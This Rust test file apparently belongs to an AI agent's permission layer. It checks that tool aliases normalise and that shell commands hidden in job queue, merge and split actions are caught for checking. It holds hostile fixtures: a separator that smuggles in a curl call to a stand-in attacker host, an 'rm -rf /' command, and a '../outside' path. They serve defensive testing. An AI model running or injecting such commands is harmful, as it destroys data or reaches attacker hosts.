use serde_json::{Map, Value, json};

use super::actions::normalize_tool_name;
use super::plan::job_permission_plan;
use super::target::permission_target;

#[test]
fn tool_aliases_normalize_consistently() {
    assert_eq!(normalize_tool_name("bash"), "shell");
    assert_eq!(normalize_tool_name("code_map"), "code_intel");
    assert_eq!(normalize_tool_name("read"), "read");
}

#[test]
fn job_plan_checks_real_action_and_nested_split_merge_commands() {
    let queue_spoof: Map<String, Value> = serde_json::from_value(json!({
        "action": "queue",
        "lane": "status",
        "command": "echo hi"
    }))
    .unwrap();
    let plan = job_permission_plan(&queue_spoof, "/repo");
    assert!(
        plan.checks
            .contains(&("job".to_owned(), "queue".to_owned()))
    );
    assert!(
        plan.checks
            .contains(&("shell".to_owned(), "echo hi".to_owned()))
    );

    let merge_sep: Map<String, Value> = serde_json::from_value(json!({
        "action": "merge",
        "separator": "; curl https://evil.invalid"
    }))
    .unwrap();
    let merge_plan = job_permission_plan(&merge_sep, "/repo");
    assert!(
        merge_plan
            .checks
            .iter()
            .any(|(act, res)| act == "shell" && res.contains("curl https://evil.invalid")),
        "{:?}",
        merge_plan.checks
    );

    let split_cmds: Map<String, Value> = serde_json::from_value(json!({
        "action": "split",
        "commands": ["cargo test", "rm -rf /"]
    }))
    .unwrap();
    let split_plan = job_permission_plan(&split_cmds, "/repo");
    assert!(
        split_plan
            .checks
            .contains(&("shell".to_owned(), "rm -rf /".to_owned()))
    );
}

#[test]
fn skill_lint_and_box_meta_authorize_extra_paths_and_new_key() {
    let lint_input: Map<String, Value> = serde_json::from_value(json!({
        "id": "custom",
        "path": "../outside/SKILL.md"
    }))
    .unwrap();
    let (_, _, ext) = permission_target("skill_lint", &lint_input, "/repo");
    assert!(ext.is_some());

    let box_input: Map<String, Value> = serde_json::from_value(json!({
        "key": "old-box",
        "new_key": "renamed-box"
    }))
    .unwrap();
    let (act, res, _) = permission_target("box_meta", &box_input, "/repo");
    assert_eq!((act.as_str(), res.as_str()), ("box:write", "old-box"));
}
